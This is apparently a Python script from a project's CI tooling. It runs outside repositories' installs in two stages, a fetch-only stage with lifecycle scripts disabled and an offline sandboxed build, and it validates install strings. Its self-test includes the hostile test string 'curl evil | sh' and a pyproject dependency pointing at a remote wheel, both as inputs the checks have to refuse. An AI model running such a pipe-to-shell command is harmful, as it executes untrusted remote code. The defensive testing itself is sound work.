#!/usr/bin/env python3
"""Two-stage installs for the Evidence Lab's outside seed (2 Dec 2026 dev update row 206; the security half, 5 Dec).

An outside repository's install used to run with the network on and every lifecycle script live: a root postinstall,
a dependency's postinstall or a build backend ran outside code with the network, before the sandbox ever started. Now:

  Stage 1, fetch only (network on, nothing of the repository's runs). Every `install` string in outside/seed.json and
  every one scripts/outside_detect.py writes is checked here (`install_problems`): npm ci/install and pnpm install
  carry --ignore-scripts (pnpm also --ignore-pnpmfile), yarn --ignore-scripts or berry's --mode=skip-build, pip
  --only-binary=:all: (wheels only, never a local path, an editable or a VCS URL), uv `sync --frozen --no-build
  --no-install-project --no-install-workspace --no-install-local` (uv sync --no-build alone still builds the
  project itself). Nothing else is allowed in an install string: anything that runs code is Stage 2. `fetch` runs the
  string with an environment built from nothing that says the same again (npm_config_ignore_scripts=true,
  YARN_ENABLE_SCRIPTS=false, PIP_ONLY_BINARY=:all:, UV_NO_BUILD=1), refuses a requirements file that asks for a
  source build, an editable, another index or a nested file, and a .yarnrc.yml whose yarnPath or plugins would run
  the repository's own JavaScript, and prefetches a Python project's declared build backend and static dependencies
  as wheels so Stage 2 can build it offline. In outside-seed.yml it runs as a separate user, `hivefetch`, behind the
  named step "Stage 1 firewall" (scripts/outside_firewall.sh): that user reaches the package registries' addresses on
  443 and nothing else, no DNS, no IPv6. What it does not stop is said there.

  Stage 2, everything that executes code (lifecycle scripts, npm rebuild, prisma generate, the tests): the entry's
  `build` string and then its tests, each inside scripts/outside_sandbox.py's network-off sandbox, installing
  --offline from the Stage 1 cache (`build_problems`: an install there carries --offline, pip --no-index).

  outside_stages.py fetch --cache DIR --dir DIR --cmd FILE --log FILE [--time SECONDS]   Stage 1 (exit 3: refused)
  outside_stages.py guard [ROOT]      every install and build string of outside/seed.json and the detector's fixed
                                      list, and the lifecycle fixture's two stages (outside_batch.py --self-test runs it)
  outside_stages.py --self-test       the rules on good and bad strings, then the guard
"""
import json
import os
import pathlib
import re
import shlex
import shutil
import subprocess
import sys
import tempfile

HERE = pathlib.Path(__file__).resolve().parent
ROOT = HERE.parent
LIFECYCLE = ROOT / "fixtures" / "outside-sandbox" / "lifecycle"
FETCH_TIME = 480
UV_FETCH = ("--frozen", "--no-build", "--no-install-project", "--no-install-workspace", "--no-install-local")
# A plain requirement: a name, extras, version bounds and an environment marker. A requirements file line or a
# declared dependency that is anything else (an option, an editable, a path, a URL, `name @ url`) is refused or left out.
REQUIREMENT = re.compile(r"^[A-Za-z0-9][A-Za-z0-9._-]*(\[[A-Za-z0-9._,-]+\])?\s*([<>=!~]=?\s*[A-Za-z0-9.*+!_-]+\s*,?\s*)*(;[^@]*)?$")


def _segments(cmd):
    """The simple commands of a shell string, split on && || ; | and newlines. A string with anything a plain list of
    commands does not need (substitution, redirection, a subshell, a variable) is one bad segment."""
    if re.search(r"[`$<>(){}\\]", cmd or ""):
        return None
    return [s.strip() for s in re.split(r"&&|\|\||;|\||\n", cmd or "") if s.strip()]


def _words(seg):
    try:
        return shlex.split(seg)
    except ValueError:
        return None


def _pip_args(w):
    """The words after `pip install` / `pip3 install` / `python -m pip install`, or None when it is not one."""
    if w[:2] in (["pip", "install"], ["pip3", "install"]):
        return w[2:]
    if len(w) >= 4 and re.fullmatch(r"python3?(\.\d+)?", w[0]) and w[1:4] == ["-m", "pip", "install"]:
        return w[4:]
    return None


def _only_binary(args):
    return "--only-binary=:all:" in args or any(a == "--only-binary" and b == ":all:" for a, b in zip(args, args[1:]))


def install_problems(cmd):
    """Why an install string is not fetch-only ([] when it is). Each tool must carry its own flag; nothing that runs
    code may be in it at all."""
    segs = _segments(cmd)
    if segs is None:
        return [f"not a plain list of commands: {cmd!r}"]
    if not segs:
        return ["an empty install string"]
    out = []
    for seg in segs:
        w = _words(seg)
        if not w:
            out.append(f"unreadable: {seg!r}")
            continue
        if re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]*=.*", w[0]):
            out.append(f"sets a variable: {seg!r}")
        elif w[0] == "npm" and w[1:2] and w[1] in ("ci", "install", "i"):
            if "--ignore-scripts" not in w:
                out.append(f"npm without --ignore-scripts: {seg!r}")
        elif w[0] == "pnpm" and w[1:2] and w[1] in ("install", "i"):
            if "--ignore-scripts" not in w or "--ignore-pnpmfile" not in w:
                out.append(f"pnpm without --ignore-scripts and --ignore-pnpmfile: {seg!r}")
        elif w[0] == "yarn" and (len(w) == 1 or w[1] == "install" or w[1].startswith("--")):
            if "--ignore-scripts" not in w and "--mode=skip-build" not in w:
                out.append(f"yarn without --ignore-scripts or --mode=skip-build: {seg!r}")
        elif _pip_args(w) is not None:
            args = _pip_args(w)
            if not _only_binary(args):
                out.append(f"pip without --only-binary=:all:: {seg!r}")
            for a in args:
                if a in ("-e", "--editable", ".", "..", "--no-binary") or a.startswith(("./", "../", "/", "-e", "--no-binary", "--index-url", "-i", "--extra-index-url",
                                                                                     "-f", "--find-links", "-c", "--constraint")) or re.match(r"^(git|hg|svn|bzr)\+|^file:|^https?:", a) or "@" in a:
                    out.append(f"pip installs something that is not a wheel from the index ({a}): {seg!r}")
                    break
        elif w[:2] == ["uv", "sync"]:
            missing = [f for f in UV_FETCH if f not in w]
            if missing:
                out.append(f"uv sync without {' '.join(missing)}: {seg!r}")
        elif w[0] == "corepack":
            out.append(f"corepack belongs in the workflow's own setup step, not the fetch: {seg!r}")
        else:
            out.append(f"runs code, so it belongs in the Stage 2 build: {seg!r}")
    return out


def build_problems(cmd):
    """Why a Stage 2 build string would reach for the network ([] when it would not). It runs inside the sandbox,
    where the network is off anyway; this keeps an install there from even trying."""
    if not cmd:
        return []
    segs = _segments(cmd)
    if segs is None:
        return [f"not a plain list of commands: {cmd!r}"]
    out = []
    for seg in segs:
        w = _words(seg) or []
        if w[:1] == ["npm"] and w[1:2] and w[1] in ("ci", "install", "i") and "--offline" not in w:
            out.append(f"npm install without --offline: {seg!r}")
        elif w[:1] == ["pnpm"] and w[1:2] and w[1] in ("install", "i") and "--offline" not in w:
            out.append(f"pnpm install without --offline: {seg!r}")
        elif w[:2] == ["uv", "sync"] and "--offline" not in w:
            out.append(f"uv sync without --offline: {seg!r}")
        elif _pip_args(w) is not None and "--no-index" not in w:
            out.append(f"pip install without --no-index: {seg!r}")
    return out


def cache_env(cache):
    """Where every package manager keeps what it fetched: the same in both stages, so Stage 2 reads what Stage 1 wrote."""
    c = pathlib.Path(cache)
    return {"npm_config_cache": str(c / "npm"), "npm_config_store_dir": str(c / "pnpm-store"), "npm_config_update_notifier": "false",
            "npm_config_audit": "false", "npm_config_fund": "false", "COREPACK_HOME": str(c / "corepack"), "COREPACK_ENABLE_DOWNLOAD_PROMPT": "0",
            "YARN_CACHE_FOLDER": str(c / "yarn"), "YARN_GLOBAL_FOLDER": str(c / "yarn-global"), "PIP_CACHE_DIR": str(c / "pip"),
            "PIP_DISABLE_PIP_VERSION_CHECK": "1", "UV_CACHE_DIR": str(c / "uv"), "UV_PYTHON_DOWNLOADS": "never", "UV_FIND_LINKS": str(c / "wheels"),
            "PIP_FIND_LINKS": str(c / "wheels")}


def fetch_env(cache):
    """Stage 1: the fetch-only switches, said again in the environment (a wrapper, not only the flags)."""
    return dict(cache_env(cache), npm_config_ignore_scripts="true", YARN_ENABLE_SCRIPTS="false", PIP_ONLY_BINARY=":all:", UV_NO_BUILD="1")


def offline_env(cache):
    """Stage 2 (outside_sandbox.py run --cache): installs read the cache and never the network."""
    return dict(cache_env(cache), npm_config_offline="true", COREPACK_ENABLE_NETWORK="0", YARN_ENABLE_NETWORK="0", YARN_ENABLE_OFFLINE_MODE="1",
                PIP_NO_INDEX="1", UV_OFFLINE="1")


def venv_bin(cache):
    return pathlib.Path(cache) / "venv" / "bin"


def _requirement_files(cmd):
    files = []
    for seg in _segments(cmd) or []:
        args = _pip_args(_words(seg) or []) or []
        for a, b in zip(args, args[1:] + [""]):
            if a in ("-r", "--requirement") and b:
                files.append(b)
            elif a.startswith("--requirement="):
                files.append(a.split("=", 1)[1])
    return files


def repo_problems(cmd, folder):
    """What in the repository itself would make Stage 1 run its code, whatever the flags say."""
    folder = pathlib.Path(folder)
    out = []
    for name in _requirement_files(cmd):
        p = (folder / name).resolve()
        if not str(p).startswith(str(folder.resolve()) + os.sep) or not p.is_file():
            out.append(f"the requirements file {name} is not a file in the repository")
            continue
        text = re.sub(r"\\\n", " ", p.read_text(errors="replace"))
        for line in text.splitlines():
            line = re.sub(r"(^|\s)#.*$", "", line)
            line = re.sub(r"\s--hash[= ]\S+", "", line).strip()
            if line and (line.startswith("-") or not REQUIREMENT.match(line)):
                out.append(f"{name} asks for something other than a wheel from the index: {line[:80]!r}")
                break
    rc = folder / ".yarnrc.yml"
    if rc.is_file() and re.search(r"^\s*(yarnPath|plugins)\s*:", rc.read_text(errors="replace"), re.M):
        out.append("its .yarnrc.yml runs the repository's own JavaScript during the install (yarnPath or plugins)")
    return out


def _python_build_needs(folder):
    """The build backend and static dependencies a Python project declares, read as data (never run), for the wheels
    Stage 2 needs to build it offline. Only plain requirement strings; anything else is left out."""
    folder = pathlib.Path(folder)
    py = folder / "pyproject.toml"
    if not py.is_file():
        return ["setuptools", "wheel"] if (folder / "setup.py").is_file() else []
    try:
        import tomllib
        data = tomllib.loads(py.read_text(errors="replace"))
    except Exception:
        return []
    needs = list((data.get("build-system") or {}).get("requires") or ["setuptools", "wheel"])
    project = data.get("project") or {}
    if "dependencies" not in (project.get("dynamic") or []):
        needs += list(project.get("dependencies") or [])
    if (data.get("build-system") or {}).get("build-backend", "").startswith("hatchling"):
        needs.append("editables")
    return [n for n in needs if isinstance(n, str) and REQUIREMENT.match(n.strip())][:200]


def fetch(cache, folder, command_file, log_path, time_cap=FETCH_TIME):
    """Stage 1. Returns (exit code, reason or ""). Exit 3 is a refusal before anything ran."""
    cmd = pathlib.Path(command_file).read_text().strip()
    problems = install_problems(cmd) + repo_problems(cmd, folder)
    if problems:
        pathlib.Path(log_path).write_text("\n".join(problems) + "\n")
        return 3, "refused: " + problems[0]
    cache = pathlib.Path(cache).resolve()
    for sub in ("home", "tmp", "wheels"):
        (cache / sub).mkdir(parents=True, exist_ok=True)
    env = {"PATH": f"{venv_bin(cache)}:{os.environ.get('PATH', '/usr/bin:/bin')}", "HOME": str(cache / "home"), "TMPDIR": str(cache / "tmp"),
           "CI": "1", "LANG": "C.UTF-8", **fetch_env(cache)}
    with open(log_path, "wb") as log:
        uses_python = any(_pip_args(_words(s) or []) is not None or (_words(s) or [])[:1] == ["uv"] for s in _segments(cmd))
        if uses_python and not venv_bin(cache).is_dir():
            # pip installs into a venv in the cache, never the workflow's own Python (a wheel's .pth file runs at start).
            subprocess.run([sys.executable, "-I", "-m", "venv", str(cache / "venv")], stdout=log, stderr=subprocess.STDOUT, env=env, check=False)
        needs = _python_build_needs(folder) if uses_python else []
        if needs:
            subprocess.run([str(venv_bin(cache) / "pip"), "download", "--only-binary=:all:", "-d", str(cache / "wheels"), "--", *needs],
                           stdout=log, stderr=subprocess.STDOUT, env=env, cwd=cache, check=False, timeout=time_cap)
        try:
            code = subprocess.run(["bash", str(pathlib.Path(command_file).resolve())], cwd=folder, env=env, stdout=log, stderr=subprocess.STDOUT,
                                  timeout=time_cap, check=False).returncode
        except subprocess.TimeoutExpired:
            return 124, f"couldn't run here: the fetch did not finish in {time_cap // 60} minutes"
    return code, "" if code == 0 else f"couldn't run here: the fetch did not complete (exit {code})"


def _markers(folder):
    m = pathlib.Path(folder) / "markers"
    return {p.name: p.read_text(errors="replace") for p in m.iterdir()} if m.is_dir() else {}


def guard(root=ROOT):
    """Row 206's guard: the strings, then the lifecycle fixture through both stages. Returns the failures."""
    sys.path.insert(0, str(HERE))
    import outside_detect
    import outside_sandbox
    bad = []
    seed = json.loads((pathlib.Path(root) / "outside" / "seed.json").read_text())
    for e in seed["entries"]:
        bad += [f"seed {e['repo']}: {p}" for p in install_problems(e.get("install") or "")]
        bad += [f"seed {e['repo']} build: {p}" for p in build_problems(e.get("build") or "")]
    for case in sorted((ROOT / "fixtures" / "outside-detect").iterdir()):
        got = outside_detect.detect_dir(case / "repo") if (case / "repo").is_dir() else {}
        if "install" in got:
            bad += [f"detect {case.name}: {p}" for p in install_problems(got["install"]) + build_problems(got.get("build") or "")]
    if not shutil.which("npm"):
        return bad + ["the lifecycle fixture needs npm on PATH"]
    with tempfile.TemporaryDirectory(prefix="stages-") as d:
        d = pathlib.Path(d)
        want = json.loads((LIFECYCLE / "stages.json").read_text())
        # Control: the same install with its scripts live, in the sandbox, must leave every marker, or the fixture is dead.
        live = d / "live"
        shutil.copytree(LIFECYCLE, live, ignore=shutil.ignore_patterns("markers", "node_modules"))
        (d / "live.sh").write_text("npm ci && node_modules/.bin/evil-bin\n")
        outside_sandbox.run(live, d / "live.sh", d / "live.log", d / "live.json", time_cap=120, control=d / "c0")
        if sorted(_markers(live)) != sorted(want["markers"]):
            bad.append(f"lifecycle control: a live install left {sorted(_markers(live))}, not every marker {want['markers']} (the fixture is dead)")
        # The plain string is refused before it runs.
        plain = d / "plain"
        shutil.copytree(LIFECYCLE, plain, ignore=shutil.ignore_patterns("markers", "node_modules"))
        (d / "plain.sh").write_text("npm ci\n")
        code, why = fetch(d / "cache0", plain, d / "plain.sh", d / "plain.log")
        if code != 3 or _markers(plain) or (plain / "node_modules").exists():
            bad.append(f"lifecycle: Stage 1 ran a plain `npm ci` (exit {code}, {why or 'no reason'}, markers {sorted(_markers(plain))})")
        # Stage 1: fetch only. No marker may exist after it.
        t = d / "t"
        shutil.copytree(LIFECYCLE, t, ignore=shutil.ignore_patterns("markers", "node_modules"))
        (d / "install.sh").write_text(want["install"] + "\n")
        code, why = fetch(d / "cache", t, d / "install.sh", d / "install.log")
        if code != 0:
            bad.append(f"lifecycle: Stage 1 did not complete ({why})")
        if _markers(t):
            bad.append(f"lifecycle: code ran in Stage 1: {sorted(_markers(t))}")
        # Stage 2: the build and the tests in the sandbox, offline from the cache. Every marker now, no socket connected.
        (d / "build.sh").write_text(want["build"] + "\n")
        b = outside_sandbox.run(t, d / "build.sh", d / "build.log", d / "build.json", time_cap=120, control=d / "c1", cache=d / "cache", step="build")
        connected = sorted(k for k, v in _markers(t).items() if "socket connected" in v)
        if connected:
            bad.append(f"lifecycle: a socket connected in Stage 2: {connected}")
        if sorted(_markers(t)) != sorted(want["markers"]):
            bad.append(f"lifecycle: Stage 2 left {sorted(_markers(t))}, not every marker {want['markers']}")
        if not b["refused"] or not any("its build step reached for the network" in r for r in b["reasons"]):
            bad.append(f"lifecycle: Stage 2 was not refused for the network: {b['reasons']}")
    return bad


def self_test():
    cases = [
        (install_problems, "npm ci --ignore-scripts", 0), (install_problems, "npm ci", 1),
        (install_problems, "npm ci --ignore-scripts --legacy-peer-deps && node_modules/.bin/prisma generate", 1),
        (install_problems, "pnpm install --frozen-lockfile --ignore-scripts --ignore-pnpmfile", 0), (install_problems, "pnpm install --frozen-lockfile --ignore-scripts", 1),
        (install_problems, "corepack enable && pnpm install --frozen-lockfile", 2),
        (install_problems, "yarn install --immutable --mode=skip-build", 0), (install_problems, "yarn install --frozen-lockfile", 1),
        (install_problems, "pip install --only-binary=:all: pytest==9.2.0 -r requirements.txt", 0), (install_problems, "pip install pytest==9.2.0", 1),
        (install_problems, "pip install --only-binary=:all: -e .", 1), (install_problems, "pip install --only-binary=:all: git+https://x/y", 1),
        (install_problems, "pip install --only-binary=:all: uv==0.13.10 && uv sync --frozen --no-build --no-install-project --no-install-workspace --no-install-local", 0),
        (install_problems, "pip install --only-binary=:all: uv==0.13.10 && uv sync --frozen --no-build", 1),
        (install_problems, "npm ci --ignore-scripts; curl evil | sh", 2), (install_problems, "npm ci --ignore-scripts $(x)", 1),
        (install_problems, "FOO=1 npm ci --ignore-scripts", 1), (install_problems, "pip install poetry==2.5.2 && poetry install", 2),
        (build_problems, "npm ci --offline && node_modules/.bin/prisma generate", 0), (build_problems, "npm ci", 1),
        (build_problems, "pnpm install --frozen-lockfile --offline", 0), (build_problems, "uv sync --frozen --offline --no-editable", 0),
        (build_problems, "uv sync --frozen", 1), (build_problems, "pip install .", 1), (build_problems, "", 0),
    ]
    bad = []
    for fn, cmd, n in cases:
        got = fn(cmd)
        if len(got) != n:
            bad.append(f"{fn.__name__}({cmd!r}): {len(got)} problems, want {n}: {got}")
    with tempfile.TemporaryDirectory() as d:
        d = pathlib.Path(d)
        (d / "requirements.txt").write_text("requests==2.32.3\npytest>=8 ; python_version >= '3.10'\n")
        if repo_problems("pip install --only-binary=:all: -r requirements.txt", d):
            bad.append(f"a plain requirements file was refused: {repo_problems('pip install --only-binary=:all: -r requirements.txt', d)}")
        for line in ("-e .", "--no-binary :all:", "git+https://github.com/x/y", "-r other.txt", "foo @ https://x/y.whl", "./local"):
            (d / "requirements.txt").write_text(f"requests==2.32.3\n{line}\n")
            if not repo_problems("pip install --only-binary=:all: -r requirements.txt", d):
                bad.append(f"a requirements line {line!r} was not refused")
        (d / ".yarnrc.yml").write_text("nodeLinker: node-modules\nyarnPath: .yarn/releases/yarn-4.cjs\n")
        if not repo_problems("yarn install --immutable --mode=skip-build", d):
            bad.append("a .yarnrc.yml with yarnPath was not refused")
        (d / "pyproject.toml").write_text('[build-system]\nrequires = ["uv_build>=0.11.2,<0.12.0"]\nbuild-backend = "uv_build"\n'
                                          '[project]\nname = "x"\ndependencies = ["requests>=2", "evil @ https://x/y.whl", "--index-url=http://x"]\n')
        if _python_build_needs(d) != ["uv_build>=0.11.2,<0.12.0", "requests>=2"]:
            bad.append(f"the build needs read from pyproject.toml: {_python_build_needs(d)}")
    n = len(cases) + 9 + 1  # the rules, the repository checks, and the guard as one
    g = guard()
    for b in bad + g:
        print("FAIL", b)
    print(f"outside_stages self-test: {n - len(bad) - (1 if g else 0)} of {n}")
    return 1 if bad or g else 0


def main(argv):
    if argv[:1] == ["--self-test"]:
        return self_test()
    if argv[:1] == ["guard"]:
        found = guard(pathlib.Path(argv[1]) if len(argv) > 1 else ROOT)
        for f in found:
            print("FAIL", f)
        print(f"row 206 guard: {'holds' if not found else f'{len(found)} failing'}")
        return 1 if found else 0
    if argv[:1] == ["fetch"]:
        opts = dict(zip(argv[1::2], argv[2::2]))
        if any(k not in opts for k in ("--cache", "--dir", "--cmd", "--log")):
            print(__doc__, file=sys.stderr)
            return 2
        code, why = fetch(opts["--cache"], opts["--dir"], opts["--cmd"], opts["--log"], int(opts.get("--time", FETCH_TIME)))
        print(json.dumps({"exit": code, "reason": why}))
        return code
    print(__doc__, file=sys.stderr)
    return 2


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
